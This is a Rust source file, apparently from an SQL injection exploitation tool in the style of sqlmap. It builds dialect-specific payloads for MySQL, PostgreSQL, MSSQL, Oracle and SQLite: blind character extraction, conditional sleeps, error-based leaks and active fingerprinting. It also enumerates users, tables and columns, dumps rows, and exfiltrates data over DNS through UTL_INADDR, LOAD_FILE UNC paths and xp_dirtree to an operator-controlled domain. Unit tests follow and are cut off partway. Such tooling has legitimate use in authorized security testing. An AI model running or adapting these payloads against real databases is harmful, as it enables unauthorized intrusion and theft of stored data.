//! Per-DBMS SQL dialect: the concrete SQL fragments the extraction engine needs
//! to retrieve data from a confirmed injection point.
//!
//! A [`Dialect`] turns high-level requests (banner, current database, the
//! `n`-th table name, …) into *scalar subquery* SQL strings, and provides the
//! blind-retrieval primitives (`LENGTH`, `ASCII(SUBSTRING(...))`, conditional
//! `SLEEP`). MySQL/MariaDB, PostgreSQL, Microsoft SQL Server, Oracle and SQLite
//! each have their own catalog sources, pagination and string functions; other
//! back-ends fall back to the SQL-standard (PostgreSQL-shaped) forms.
//!
//! The two-level model (`db`.`table`) maps to a *schema* and a table: on
//! PostgreSQL/MSSQL/Oracle `-D`/`--current-db` therefore names the schema
//! (`public`, `dbo`, the Oracle owner), which is what `--tables`/`--columns`
//! filter on. SQLite has a single database and no users, so those lists degrade
//! accordingly. Time-based blind needs an inline sleep expression: MySQL and
//! PostgreSQL have one; MSSQL/Oracle are best-effort and SQLite has none (use
//! boolean/UNION there).
//!
//! String values passed into SQL (schema/table names in `WHERE` clauses) are
//! hex-encoded via [`Dialect::string_literal`] on back-ends that accept `0x...`
//! literals, and single-quoted elsewhere, so they never introduce quotes that
//! would clash with the injection boundary.

use crate::Dbms;

/// A separator used to join a row's columns for a single-request dump. Chosen
/// to be vanishingly unlikely to occur inside real column data (`~|~`).
pub const ROW_SEP: &str = "~|~";
/// Hex encoding of [`ROW_SEP`] for MySQL (`0x7e7c7e`).
const ROW_SEP_HEX: &str = "0x7e7c7e";
/// Placeholder a NULL column becomes in a dump so positions stay aligned.
const NULL_TOKEN: &str = "NULL";
/// Hex of [`NULL_TOKEN`] (`0x4e554c4c`).
const NULL_TOKEN_HEX: &str = "0x4e554c4c";

/// SQL builder bound to one back-end.
#[derive(Debug, Clone, Copy)]
pub struct Dialect {
    pub dbms: Dbms,
}

/// A DNS-exfiltration payload, returned by [`Dialect::dns_exfil_payload`]: how
/// it must be woven into the request.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum DnsPayload {
    /// A boolean expression, usable directly where any other inline
    /// condition is (e.g. appended after `AND`).
    Inline(String),
    /// A second statement; the caller prefixes it with `;`.
    Stacked(String),
}

impl Dialect {
    pub fn for_dbms(dbms: Dbms) -> Self {
        Dialect { dbms }
    }

    fn is_mysql(&self) -> bool {
        matches!(self.dbms, Dbms::MySql)
    }

    // ---- string / identifier encoding -------------------------------------

    /// Encode `s` as a quote-free SQL string literal. MySQL/MSSQL accept hex
    /// byte-string literals (`0x...`); the others single-quote and double any
    /// embedded quotes.
    pub fn string_literal(&self, s: &str) -> String {
        match self.dbms {
            Dbms::MySql => {
                if s.is_empty() {
                    // 0x is not a valid empty literal everywhere; use ''.
                    "''".to_string()
                } else {
                    let hex: String = s.bytes().map(|b| format!("{b:02x}")).collect();
                    format!("0x{hex}")
                }
            }
            Dbms::MsSql => {
                if s.is_empty() {
                    "''".to_string()
                } else {
                    // Not a bare `0x...` hex literal: MSSQL's binary/varchar
                    // type precedence converts the *comparison target* to
                    // varbinary, not the hex literal to text, and
                    // `information_schema`'s columns are NVARCHAR (UTF-16) —
                    // a single-byte hex literal then matches nothing.
                    // Verified live: `table_schema=0x64626f` ('dbo') silently
                    // matched zero rows. `CHAR(n)+CHAR(n)+...` builds a
                    // VARCHAR from byte values directly, sidestepping the
                    // conversion entirely.
                    // shortcut: ASCII-only (CHAR() takes 0-255); fine for the
                    // identifiers/ASCII markers this is used for today — a
                    // non-ASCII schema/table name would need NCHAR() instead.
                    s.bytes()
                        .map(|b| format!("CHAR({b})"))
                        .collect::<Vec<_>>()
                        .join("+")
                }
            }
            _ => format!("'{}'", s.replace('\'', "''")),
        }
    }

    /// Concatenate `parts` (each already a valid SQL expression) into one
    /// string expression. MySQL/PostgreSQL/MSSQL all support a variadic
    /// `CONCAT(...)`; Oracle's `CONCAT` takes exactly two arguments, and
    /// SQLite's `concat()` is too new to rely on (added in 3.44, 2023), so
    /// both use the portable `||` operator instead.
    pub fn concat(&self, parts: &[&str]) -> String {
        match self.dbms {
            Dbms::MySql | Dbms::PostgreSql | Dbms::MsSql => {
                format!("CONCAT({})", parts.join(","))
            }
            _ => parts.join("||"),
        }
    }

    /// Quote an identifier (schema/table/column name) for direct use.
    pub fn ident(&self, name: &str) -> String {
        match self.dbms {
            Dbms::MsSql => format!("[{}]", name.replace(']', "]]")),
            Dbms::PostgreSql | Dbms::Oracle | Dbms::Sqlite | Dbms::Firebird => {
                format!("\"{}\"", name.replace('"', "\"\""))
            }
            _ => format!("`{}`", name.replace('`', "``")),
        }
    }

    /// `schema`.`table`, each identifier quoted. SQLite has no schema level, so
    /// only the table is produced.
    pub fn qualified(&self, schema: &str, table: &str) -> String {
        if matches!(self.dbms, Dbms::Sqlite) {
            self.ident(table)
        } else {
            format!("{}.{}", self.ident(schema), self.ident(table))
        }
    }

    // ---- blind-retrieval primitives ---------------------------------------

    /// Scalar expression giving the length of `expr` in characters.
    pub fn length(&self, expr: &str) -> String {
        match self.dbms {
            // MSSQL has no LENGTH; LEN gives character count.
            Dbms::MsSql => format!("LEN(({expr}))"),
            // PostgreSQL's LENGTH has no bigint overload (unlike every other
            // back-end here, which all implicitly convert) — a row count
            // (COUNT(*)) read through the blind channel hits this directly.
            // Found live: `LENGTH((count_subquery))` errored outright,
            // "function length(bigint) does not exist".
            Dbms::PostgreSql => format!("LENGTH((({expr}))::text)"),
            _ => format!("LENGTH(({expr}))"),
        }
    }

    /// Scalar expression giving the character code of the `pos`-th (1-based)
    /// character of `expr`.
    pub fn char_code_at(&self, expr: &str, pos: usize) -> String {
        match self.dbms {
            // MySQL: comma-form SUBSTRING + ASCII.
            Dbms::MySql => format!("ASCII(SUBSTRING(({expr}),{pos},1))"),
            // MSSQL: unlike LEN, SUBSTRING has no implicit int->varchar
            // conversion at all (not just bigint, any int) — found live:
            // "Argument data type int is invalid for argument 1 of
            // substring function" on a plain numeric literal. Cast first,
            // same as `error_payloads` already does for the same reason.
            Dbms::MsSql => {
                format!("ASCII(SUBSTRING(CAST(({expr}) AS NVARCHAR(4000)),{pos},1))")
            }
            // Oracle: SUBSTR + ASCII.
            Dbms::Oracle => format!("ASCII(SUBSTR(({expr}),{pos},1))"),
            // SQLite: no ASCII; UNICODE gives the code point, SUBSTR the char.
            Dbms::Sqlite => format!("UNICODE(SUBSTR(({expr}),{pos},1))"),
            // PostgreSQL: SUBSTRING is as strict as LENGTH about its input
            // type (see `length`'s doc comment), so cast first.
            Dbms::PostgreSql => {
                format!("ASCII(SUBSTRING((({expr}))::text FROM {pos} FOR 1))")
            }
            // Fallback: SQL-standard SUBSTRING(... FROM ... FOR ...).
            _ => format!("ASCII(SUBSTRING(({expr}) FROM {pos} FOR 1))"),
        }
    }

    /// A boolean condition that, injected into a time-based point, delays the
    /// response by `secs` seconds only when `cond` is true.
    ///
    /// Callers append this directly after `AND ` (see `extract::confirm_time`/
    /// `eval_cond`), so on back-ends with strict boolean typing (PostgreSQL,
    /// Oracle — unlike MySQL/SQLite, neither accepts a bare integer as a
    /// predicate) the returned text must itself be a full boolean predicate,
    /// not just a scalar `CASE` expression.
    ///
    /// MSSQL has no inline form at all (`WAITFOR` is a T-SQL statement, not
    /// usable inside a `WHERE` clause) — see [`Self::stacked_cond_sleep`].
    pub fn cond_sleep(&self, cond: &str, secs: u32) -> String {
        match self.dbms {
            Dbms::PostgreSql => {
                // `pg_sleep` returns void, so the scalar subquery form yields 1
                // after the sleep; `1=…` is then a valid boolean predicate.
                format!("1=(SELECT CASE WHEN ({cond}) THEN (SELECT 1 FROM pg_sleep({secs})) ELSE 1 END)")
            }
            Dbms::Oracle => {
                // DBMS_PIPE.RECEIVE_MESSAGE blocks up to `secs` seconds waiting
                // for a message that never arrives, then returns 1 (timeout) —
                // EXECUTE on DBMS_PIPE is granted to PUBLIC by default. Wrapped
                // in `1=…` so the overall expression type-checks as boolean.
                format!(
                    "1=(SELECT CASE WHEN ({cond}) THEN DBMS_PIPE.RECEIVE_MESSAGE('RDS',{secs}) ELSE 1 END FROM dual)"
                )
            }
            // MySQL/MariaDB and fallback. SQLite has no sleep function, so
            // time-based blind is unsupported there (use boolean/UNION).
            // MSSQL is also excluded (never called: see `stacked_cond_sleep`).
            _ => format!("IF(({cond}),SLEEP({secs}),0)"),
        }
    }

    /// A stacked-query conditional sleep, for back-ends with no inline
    /// conditional-sleep expression. Terminates the original statement and
    /// appends a new one (`IF (cond) WAITFOR DELAY ...`); the caller prefixes
    /// it with `;`. Returns `None` on every other back-end, which all have an
    /// inline [`Self::cond_sleep`] instead.
    pub fn stacked_cond_sleep(&self, cond: &str, secs: u32) -> Option<String> {
        match self.dbms {
            Dbms::MsSql => Some(format!("IF ({cond}) WAITFOR DELAY '0:0:{secs}'")),
            _ => None,
        }
    }

    /// A DNS-exfiltration payload for `expr`: the back-end hex-encodes `expr`
    /// itself (so the result is always hostname-safe) and resolves
    /// `<hex>.{domain}`, letting an authoritative resolver for `domain` (an
    /// operator-controlled [`crate::dns`] collector) read the value out of
    /// the query it receives — no response-page or timing oracle needed, and
    /// it survives most WAFs since nothing abnormal reaches the HTTP layer.
    ///
    /// [`DnsPayload::Inline`] is a boolean expression to embed in the existing
    /// statement (Oracle's `UTL_INADDR`, MySQL's `LOAD_FILE` UNC path — the
    /// latter needs `FILE` privilege, no `secure_file_priv` restriction, and a
    /// Windows host, same as sqlmap's). [`DnsPayload::Stacked`] is a second
    /// statement the caller prefixes with `;` (MSSQL's `xp_dirtree`, a
    /// procedure call, not embeddable inside a `WHERE` clause). Returns `None`
    /// where no such primitive exists (PostgreSQL would need `COPY ... TO
    /// PROGRAM` plus an OS `nslookup`, too fragile/platform-specific to rely
    /// on; SQLite has no network primitive at all).
    pub fn dns_exfil_payload(&self, expr: &str, domain: &str) -> Option<DnsPayload> {
        match self.dbms {
            Dbms::Oracle => Some(DnsPayload::Inline(format!(
                "(SELECT UTL_INADDR.get_host_address(RAWTOHEX(UTL_RAW.CAST_TO_RAW(({expr})))||'.'||'{domain}') FROM dual) IS NOT NULL"
            ))),
            Dbms::MySql => Some(DnsPayload::Inline(format!(
                "(SELECT LOAD_FILE(CONCAT(CHAR(92),CHAR(92),HEX(({expr})),'.','{domain}',CHAR(92),CHAR(97)))) IS NOT NULL"
            ))),
            Dbms::MsSql => Some(DnsPayload::Stacked(format!(
                "EXEC master..xp_dirtree CHAR(92)+CHAR(92)+CONVERT(VARCHAR(8000),CAST(({expr}) AS VARBINARY(8000)),2)+'.{domain}'+CHAR(92)+CHAR(97)"
            ))),
            _ => None,
        }
    }

    // ---- active fingerprinting ----------------------------------------

    /// Boolean condition pairs that are `(TRUE, FALSE)` *only* on this
    /// back-end: each uses a function/pseudo-column that doesn't exist
    /// anywhere else, so on every other engine both variants error out
    /// identically (no page divergence) rather than coincidentally matching.
    /// Live-verified against PostgreSQL and MSSQL: an earlier MySQL probe
    /// using a `/*!NNNNN ...*/` version-comment was removed because every
    /// mainstream engine treats `/* ... */` as a plain comment regardless of
    /// the marker, so it diverged (wrongly) on every back-end, not just
    /// MySQL — see [`crate::mysql::fingerprint_probes`].
    pub fn fingerprint_probes(&self) -> &'static [(&'static str, &'static str)] {
        match self.dbms {
            Dbms::MySql => crate::mysql::fingerprint_probes(),
            Dbms::PostgreSql => &[
                // pg_backend_pid(): PostgreSQL-only, always a positive PID.
                (" AND pg_backend_pid()>0", " AND pg_backend_pid()<0"),
            ],
            Dbms::MsSql => &[
                // @@SPID: MSSQL's session id system variable, always > 0.
                (" AND @@SPID>0", " AND @@SPID<0"),
            ],
            Dbms::Oracle => &[
                // ROWNUM is an Oracle-only pseudo-column; a single-row DUAL
                // has ROWNUM=1 but never ROWNUM=2.
                (
                    " AND (SELECT 1 FROM DUAL WHERE ROWNUM=1)=1",
                    " AND (SELECT 1 FROM DUAL WHERE ROWNUM=2)=1",
                ),
            ],
            Dbms::Sqlite => &[
                // sqlite_version(): no other back-end has a function by
                // this name.
                (
                    " AND LENGTH(sqlite_version())>0",
                    " AND LENGTH(sqlite_version())<0",
                ),
            ],
            _ => &[],
        }
    }

    // ---- scalar info expressions ------------------------------------------

    /// The DBMS version banner.
    pub fn banner(&self) -> String {
        match self.dbms {
            Dbms::MySql => "@@version".to_string(),
            Dbms::PostgreSql => "version()".to_string(),
            Dbms::MsSql => "@@version".to_string(),
            Dbms::Oracle => "(SELECT banner FROM v$version WHERE ROWNUM=1)".to_string(),
            Dbms::Sqlite => "sqlite_version()".to_string(),
            _ => "@@version".to_string(),
        }
    }

    /// The current authenticated user.
    pub fn current_user(&self) -> String {
        match self.dbms {
            Dbms::PostgreSql => "current_user".to_string(),
            Dbms::MsSql => "SYSTEM_USER".to_string(),
            Dbms::Oracle => "(SELECT user FROM dual)".to_string(),
            // SQLite has no concept of a database user.
            Dbms::Sqlite => "(SELECT NULL)".to_string(),
            _ => "CURRENT_USER()".to_string(),
        }
    }

    /// The current/default *schema* (what `--tables`/`--columns` filter on when
    /// no `-D` is given). On MySQL this is the database.
    pub fn current_db(&self) -> String {
        match self.dbms {
            Dbms::PostgreSql => "current_schema()".to_string(),
            Dbms::MsSql => "SCHEMA_NAME()".to_string(),
            Dbms::Oracle => {
                "(SELECT SYS_CONTEXT('USERENV','CURRENT_SCHEMA') FROM dual)".to_string()
            }
            Dbms::Sqlite => "'main'".to_string(),
            _ => "DATABASE()".to_string(),
        }
    }

    // ---- error-based extraction -------------------------------------------

    /// Marks both ends of a leaked value for back-ends we fully control both
    /// delimiters on (everything but MySQL). Not a bare `~`: at least one
    /// engine's own error text can contain a literal `~` unrelated to our
    /// wrap — Oracle's ORA-01722 quotes the offending character generically
    /// ("containing '~'") — and a multi-column dump row's own `~|~`
    /// separator must stay distinguishable from the wrap markers too. A
    /// six-character literal is practically never a false hit in boilerplate
    /// error text, so `parse_error_value` can safely search for it directly
    /// instead of reasoning about which `~` in the body is "ours".
    const ERR_MARK: &str = "qQsRmP";

    /// Payloads that leak `expr` into a DBMS error message, wrapping the
    /// value with `~` (MySQL, 0x7e) or [`Self::ERR_MARK`] (every other
    /// back-end) so the extraction engine can slice it back out. Returned
    /// most-reliable-first; the engine tries each until one surfaces a
    /// value. An empty list means the back-end has no usable error channel
    /// (SQLite, whose errors do not echo subquery results).
    pub fn error_payloads(&self, expr: &str) -> Vec<String> {
        let m = Self::ERR_MARK;
        match self.dbms {
            // MySQL/MariaDB: XPATH/double-query functions (unchanged pack).
            Dbms::MySql => crate::mysql::error_payloads(expr),
            // PostgreSQL: force a text→int cast; the bad value is echoed.
            Dbms::PostgreSql => vec![
                format!(" AND 1=CAST(('{m}'||({expr})::text||'{m}') AS INT)"),
                format!(" AND 1=('{m}'||({expr})::text||'{m}')::INT"),
            ],
            // MSSQL: conversion error surfaces the nvarchar value.
            Dbms::MsSql => vec![format!(
                " AND 1=CONVERT(INT,('{m}'+CAST(({expr}) AS NVARCHAR(4000))+'{m}'))"
            )],
            // Oracle: TO_NUMBER cast failure (ORA-01722) echoes the argument
            // and needs no special grants — verified live on a default
            // Oracle 23ai Free install. CTXSYS/UTL_INADDR (tried first in an
            // earlier version) are privilege-gated and blocked there by
            // default (ORA-00904 / ORA-24247 ACL denial); kept as fallbacks
            // in case TO_NUMBER is ever unavailable.
            Dbms::Oracle => vec![
                format!(" AND 1=TO_NUMBER('{m}'||({expr})||'{m}')"),
                format!(" AND 1=CTXSYS.DRITHSX.SN(1,(SELECT '{m}'||({expr})||'{m}' FROM dual))"),
                format!(
                    " AND 1=(SELECT UTL_INADDR.GET_HOST_ADDRESS('{m}'||({expr})||'{m}') FROM dual)"
                ),
            ],
            // SQLite and others: no error-based data channel.
            _ => Vec::new(),
        }
    }

    /// Pull the value back out of an error message produced by
    /// [`Self::error_payloads`]. MySQL's payloads mark only the *start* of
    /// the value with `~`; the close is the quote MySQL's own error text
    /// adds, so the value may itself safely contain `~` (e.g. a multi-column
    /// dump row's `~|~` separator). Every other back-end's payloads mark
    /// both ends with [`Self::ERR_MARK`], so the close is simply the next
    /// occurrence of that same literal.
    pub fn parse_error_value(&self, body: &str) -> Option<String> {
        let v = if self.is_mysql() {
            // MySQL's close is the DB's own quote, which can't be far from
            // the value, so bounding by the first line after our one
            // leading `~` is safe here — and necessary, since there's no
            // closing marker we control to anchor on instead.
            let idx = body.find('~')?;
            let rest = &body[idx + 1..];
            let line_end = rest.find('\n').unwrap_or(rest.len());
            let line = &rest[..line_end];
            let end = line.find(['\'', '"']).unwrap_or(line.len());
            &line[..end]
        } else {
            let m = Self::ERR_MARK;
            let start = body.find(m)? + m.len();
            let rest = &body[start..];
            let end = rest.find(m)?;
            &rest[..end]
        };
        let v = v.trim();
        if v.is_empty() {
            None
        } else {
            Some(v.to_string())
        }
    }

    // ---- pagination -------------------------------------------------------

    /// Scalar subquery selecting `select` from `from_where`, ordered by
    /// `order`, at 0-based `offset`. Each back-end paginates differently.
    fn row_n(&self, select: &str, from_where: &str, order: &str, offset: usize) -> String {
        match self.dbms {
            Dbms::MsSql => format!(
                "(SELECT {select} FROM {from_where} ORDER BY {order} \
                 OFFSET {offset} ROWS FETCH NEXT 1 ROWS ONLY)"
            ), // shortcut: OFFSET/FETCH needs SQL Server 2012+
            Dbms::Oracle => {
                let rn = offset + 1;
                format!(
                    "(SELECT val FROM (SELECT {select} AS val, \
                     ROW_NUMBER() OVER (ORDER BY {order}) AS rn FROM {from_where}) WHERE rn={rn})"
                )
            }
            Dbms::PostgreSql | Dbms::Sqlite => format!(
                "(SELECT {select} FROM {from_where} ORDER BY {order} LIMIT 1 OFFSET {offset})"
            ),
            // MySQL/MariaDB and fallback.
            _ => format!("(SELECT {select} FROM {from_where} ORDER BY {order} LIMIT {offset},1)"),
        }
    }

    // ---- enumeration (count + per-row scalar subqueries) ------------------
    //
    // Each `*_count` is a scalar subquery giving the number of rows; each
    // `*_at(offset)` is a scalar subquery giving one value at a 0-based offset.

    pub fn users_count(&self) -> String {
        match self.dbms {
            Dbms::PostgreSql => "(SELECT COUNT(*) FROM pg_user)".to_string(),
            Dbms::MsSql => "(SELECT COUNT(*) FROM master..syslogins)".to_string(),
            Dbms::Oracle => "(SELECT COUNT(*) FROM all_users)".to_string(),
            // SQLite has no user accounts.
            Dbms::Sqlite => "(SELECT 0)".to_string(),
            _ => "(SELECT COUNT(*) FROM (SELECT DISTINCT user FROM mysql.user) q)".to_string(),
        }
    }

    pub fn user_at(&self, offset: usize) -> String {
        match self.dbms {
            Dbms::PostgreSql => self.row_n("usename", "pg_user", "usename", offset),
            Dbms::MsSql => self.row_n("name", "master..syslogins", "name", offset),
            Dbms::Oracle => self.row_n("username", "all_users", "username", offset),
            Dbms::Sqlite => "(SELECT NULL)".to_string(),
            _ => self.row_n("DISTINCT user", "mysql.user", "user", offset),
        }
    }

    pub fn dbs_count(&self) -> String {
        match self.dbms {
            Dbms::Oracle => "(SELECT COUNT(*) FROM all_users)".to_string(),
            Dbms::Sqlite => "(SELECT COUNT(*) FROM pragma_database_list)".to_string(),
            // MySQL/PostgreSQL/MSSQL expose schemas via information_schema.
            _ => "(SELECT COUNT(*) FROM information_schema.schemata)".to_string(),
        }
    }

    pub fn db_at(&self, offset: usize) -> String {
        match self.dbms {
            Dbms::Oracle => self.row_n("username", "all_users", "username", offset),
            Dbms::Sqlite => self.row_n("name", "pragma_database_list", "name", offset),
            _ => self.row_n(
                "schema_name",
                "information_schema.schemata",
                "schema_name",
                offset,
            ),
        }
    }

    pub fn tables_count(&self, db: &str) -> String {
        let lit = self.string_literal(db);
        match self.dbms {
            Dbms::Oracle => format!("(SELECT COUNT(*) FROM all_tables WHERE owner={lit})"),
            Dbms::Sqlite => "(SELECT COUNT(*) FROM sqlite_master WHERE type='table')".to_string(),
            _ => {
                format!("(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema={lit})")
            }
        }
    }

    pub fn table_at(&self, db: &str, offset: usize) -> String {
        let lit = self.string_literal(db);
        match self.dbms {
            Dbms::Oracle => self.row_n(
                "table_name",
                &format!("all_tables WHERE owner={lit}"),
                "table_name",
                offset,
            ),
            Dbms::Sqlite => self.row_n("name", "sqlite_master WHERE type='table'", "name", offset),
            _ => self.row_n(
                "table_name",
                &format!("information_schema.tables WHERE table_schema={lit}"),
                "table_name",
                offset,
            ),
        }
    }

    pub fn columns_count(&self, db: &str, table: &str) -> String {
        let ds = self.string_literal(db);
        let ts = self.string_literal(table);
        match self.dbms {
            Dbms::Oracle => format!(
                "(SELECT COUNT(*) FROM all_tab_columns WHERE owner={ds} AND table_name={ts})"
            ),
            Dbms::Sqlite => format!("(SELECT COUNT(*) FROM pragma_table_info({ts}))"),
            _ => format!(
                "(SELECT COUNT(*) FROM information_schema.columns \
                 WHERE table_schema={ds} AND table_name={ts})"
            ),
        }
    }

    /// Returns `name<space>type` for the `offset`-th column.
    pub fn column_at(&self, db: &str, table: &str, offset: usize) -> String {
        let ds = self.string_literal(db);
        let ts = self.string_literal(table);
        match self.dbms {
            Dbms::Oracle => self.row_n(
                "column_name||' '||data_type",
                &format!("all_tab_columns WHERE owner={ds} AND table_name={ts}"),
                "column_id",
                offset,
            ),
            // SQLite: pragma_table_info is a table-valued function (SQLite ≥ 3.16).
            Dbms::Sqlite => self.row_n(
                "name||' '||type",
                &format!("pragma_table_info({ts})"),
                "cid",
                offset,
            ),
            Dbms::MsSql => self.row_n(
                "column_name+' '+data_type",
                &format!("information_schema.columns WHERE table_schema={ds} AND table_name={ts}"),
                "ordinal_position",
                offset,
            ),
            Dbms::PostgreSql => self.row_n(
                "column_name||' '||data_type",
                &format!("information_schema.columns WHERE table_schema={ds} AND table_name={ts}"),
                "ordinal_position",
                offset,
            ),
            _ => format!(
                "(SELECT CONCAT(column_name,0x20,column_type) FROM information_schema.columns \
                 WHERE table_schema={ds} AND table_name={ts} ORDER BY ordinal_position \
                 LIMIT {offset},1)"
            ),
        }
    }

    pub fn dump_count(&self, db: &str, table: &str) -> String {
        format!("(SELECT COUNT(*) FROM {})", self.qualified(db, table))
    }

    /// Row `offset` of `db.table`, with the given columns concatenated by
    /// [`ROW_SEP`]. NULLs are rendered as the literal `NULL` so positions stay
    /// aligned when the result is split back into fields.
    pub fn dump_row_at(&self, db: &str, table: &str, columns: &[String], offset: usize) -> String {
        let rel = self.qualified(db, table);
        if self.is_mysql() {
            let fields: Vec<String> = columns
                .iter()
                .map(|c| format!("IFNULL({},{NULL_TOKEN_HEX})", self.ident(c)))
                .collect();
            return format!(
                "(SELECT CONCAT_WS({ROW_SEP_HEX},{}) FROM {rel} LIMIT {offset},1)",
                fields.join(","),
            );
        }
        // Non-MySQL: concatenate COALESCE(CAST(col AS text),'NULL') with the
        // back-end's string-concat operator; order by the row text so
        // pagination (which requires ORDER BY on MSSQL/Oracle) is deterministic.
        let (op, cast_as) = match self.dbms {
            Dbms::MsSql => ("+", "varchar(max)"),
            Dbms::Oracle => ("||", "VARCHAR2(4000)"),
            _ => ("||", "text"), // PostgreSQL, SQLite, fallback
        };
        let nul = format!("'{NULL_TOKEN}'");
        let parts: Vec<String> = columns
            .iter()
            .map(|c| format!("COALESCE(CAST({} AS {cast_as}),{nul})", self.ident(c)))
            .collect();
        let joiner = format!("{op}'{ROW_SEP}'{op}");
        let row = parts.join(&joiner);
        self.row_n(&row, &rel, &row, offset)
    }

    /// Wrap a user-supplied SQL query so it can be retrieved as a scalar.
    pub fn as_scalar(&self, query: &str) -> String {
        let q = query.trim().trim_end_matches(';').trim();
        if q.to_ascii_uppercase().starts_with("SELECT") {
            format!("({q})")
        } else {
            q.to_string()
        }
    }
}

/// Split a dumped row produced with [`ROW_SEP`] back into its field values,
/// mapping the NULL sentinel back to [`None`].
pub fn split_row(row: &str, ncols: usize) -> Vec<Option<String>> {
    let mut out: Vec<Option<String>> = row
        .split(ROW_SEP)
        .map(|f| {
            if f == NULL_TOKEN {
                None
            } else {
                Some(f.to_string())
            }
        })
        .collect();
    // Guard against a trailing-empty-field mismatch; pad/truncate to ncols.
    out.resize(ncols, Some(String::new()));
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn hex_string_literal_mysql() {
        let d = Dialect::for_dbms(Dbms::MySql);
        assert_eq!(d.string_literal("abc"), "0x616263");
        assert_eq!(d.string_literal(""), "''");
    }

    #[test]
    fn char_string_literal_mssql() {
        let d = Dialect::for_dbms(Dbms::MsSql);
        // Not `0x616263`: verified live that a bare hex literal is converted
        // to varbinary and compared against NVARCHAR columns, matching
        // nothing — CHAR(n)+CHAR(n)+... avoids that entirely.
        assert_eq!(d.string_literal("abc"), "CHAR(97)+CHAR(98)+CHAR(99)");
        assert_eq!(d.string_literal(""), "''");
    }

    #[test]
    fn quoted_literal_fallback() {
        let d = Dialect::for_dbms(Dbms::PostgreSql);
        assert_eq!(d.string_literal("a'b"), "'a''b'");
    }

    #[test]
    fn identifier_quoting() {
        assert_eq!(Dialect::for_dbms(Dbms::MySql).ident("tbl`x"), "`tbl``x`");
        assert_eq!(Dialect::for_dbms(Dbms::MsSql).ident("a]b"), "[a]]b]");
        assert_eq!(
            Dialect::for_dbms(Dbms::PostgreSql).ident("a\"b"),
            "\"a\"\"b\""
        );
    }

    #[test]
    fn concat_per_dbms() {
        // MySQL/PostgreSQL/MSSQL: variadic CONCAT.
        for dbms in [Dbms::MySql, Dbms::PostgreSql, Dbms::MsSql] {
            assert_eq!(
                Dialect::for_dbms(dbms).concat(&["'a'", "(x)", "'b'"]),
                "CONCAT('a',(x),'b')"
            );
        }
        // Oracle: CONCAT is 2-argument only (ORA-00909 on 3+), so use `||`.
        assert_eq!(
            Dialect::for_dbms(Dbms::Oracle).concat(&["'a'", "(x)", "'b'"]),
            "'a'||(x)||'b'"
        );
        // SQLite: concat() is too new (3.44+) to rely on; also `||`.
        assert_eq!(
            Dialect::for_dbms(Dbms::Sqlite).concat(&["'a'", "(x)", "'b'"]),
            "'a'||(x)||'b'"
        );
    }

    #[test]
    fn blind_primitives_mysql() {
        let d = Dialect::for_dbms(Dbms::MySql);
        assert_eq!(d.length("DATABASE()"), "LENGTH((DATABASE()))");
        assert_eq!(
            d.char_code_at("DATABASE()", 3),
            "ASCII(SUBSTRING((DATABASE()),3,1))"
        );
        assert_eq!(d.cond_sleep("1=1", 5), "IF((1=1),SLEEP(5),0)");
    }

    #[test]
    fn blind_primitives_other_dbms() {
        // PostgreSQL uses standard SUBSTRING(... FROM ... FOR ...) + pg_sleep,
        // both cast to ::text first — PG's LENGTH/SUBSTRING have no bigint
        // overload (unlike every other back-end here), so a numeric value
        // (a row count) read through the blind channel needs the cast or it
        // errors outright. Found live: `LENGTH((count_subquery))` failed
        // with "function length(bigint) does not exist".
        let pg = Dialect::for_dbms(Dbms::PostgreSql);
        assert_eq!(pg.length("x"), "LENGTH(((x))::text)");
        assert_eq!(
            pg.char_code_at("x", 2),
            "ASCII(SUBSTRING(((x))::text FROM 2 FOR 1))"
        );
        // The predicate itself must be boolean-typed (PG has no int->bool
        // coercion), so it is always `1=(scalar subquery)`, never a bare CASE.
        let pg_sleep = pg.cond_sleep("1=1", 3);
        assert!(pg_sleep.starts_with("1=("));
        assert!(pg_sleep.contains("pg_sleep(3)"));

        // MSSQL: LEN + comma-form SUBSTRING, the latter cast to NVARCHAR
        // first — unlike LEN, SUBSTRING has no implicit int->varchar
        // conversion at all (found live: a plain numeric literal errored,
        // "Argument data type int is invalid for argument 1 of substring
        // function"). No inline conditional sleep exists either (WAITFOR is
        // a statement); only the stacked-query form.
        let ms = Dialect::for_dbms(Dbms::MsSql);
        assert_eq!(ms.length("x"), "LEN((x))");
        assert_eq!(
            ms.char_code_at("x", 2),
            "ASCII(SUBSTRING(CAST((x) AS NVARCHAR(4000)),2,1))"
        );
        assert_eq!(
            ms.stacked_cond_sleep("1=1", 5),
            Some("IF (1=1) WAITFOR DELAY '0:0:5'".to_string())
        );
        assert_eq!(pg.stacked_cond_sleep("1=1", 5), None);

        // Oracle: SUBSTR + ASCII.
        let or = Dialect::for_dbms(Dbms::Oracle);
        assert_eq!(or.char_code_at("x", 2), "ASCII(SUBSTR((x),2,1))");
        assert_eq!(or.stacked_cond_sleep("1=1", 5), None);
        // Same boolean-predicate requirement as PostgreSQL (Oracle also has no
        // int->bool coercion); DBMS_PIPE.RECEIVE_MESSAGE provides the sleep.
        let or_sleep = or.cond_sleep("1=1", 3);
        assert!(or_sleep.starts_with("1=("));
        assert!(or_sleep.contains("DBMS_PIPE.RECEIVE_MESSAGE('RDS',3)"));

        // SQLite: UNICODE + SUBSTR, and LENGTH (no LEN/CHAR_LENGTH).
        let sl = Dialect::for_dbms(Dbms::Sqlite);
        assert_eq!(sl.length("x"), "LENGTH((x))");
        assert_eq!(sl.char_code_at("x", 2), "UNICODE(SUBSTR((x),2,1))");
    }

    #[test]
    fn enumeration_queries_interpolate() {
        let d = Dialect::for_dbms(Dbms::MySql);
        assert!(d.table_at("shop", 2).contains("table_schema=0x73686f70"));
        assert!(d.table_at("shop", 2).contains("LIMIT 2,1"));
        let dump = d.dump_row_at("shop", "users", &["id".into(), "name".into()], 0);
        assert!(dump.contains("CONCAT_WS(0x7e7c7e,IFNULL(`id`"));
        assert!(dump.contains("FROM `shop`.`users`"));
    }

    #[test]
    fn postgres_enumeration_queries() {
        let d = Dialect::for_dbms(Dbms::PostgreSql);
        assert_eq!(
            d.db_at(1),
            "(SELECT schema_name FROM information_schema.schemata \
             ORDER BY schema_name LIMIT 1 OFFSET 1)"
        );
        assert!(d.user_at(0).contains("FROM pg_user"));
        let t = d.table_at("public", 0);
        assert!(t.contains("table_schema='public'"));
        assert!(t.contains("LIMIT 1 OFFSET 0"));
        let c = d.column_at("public", "users", 0);
        assert!(c.contains("column_name||' '||data_type"));
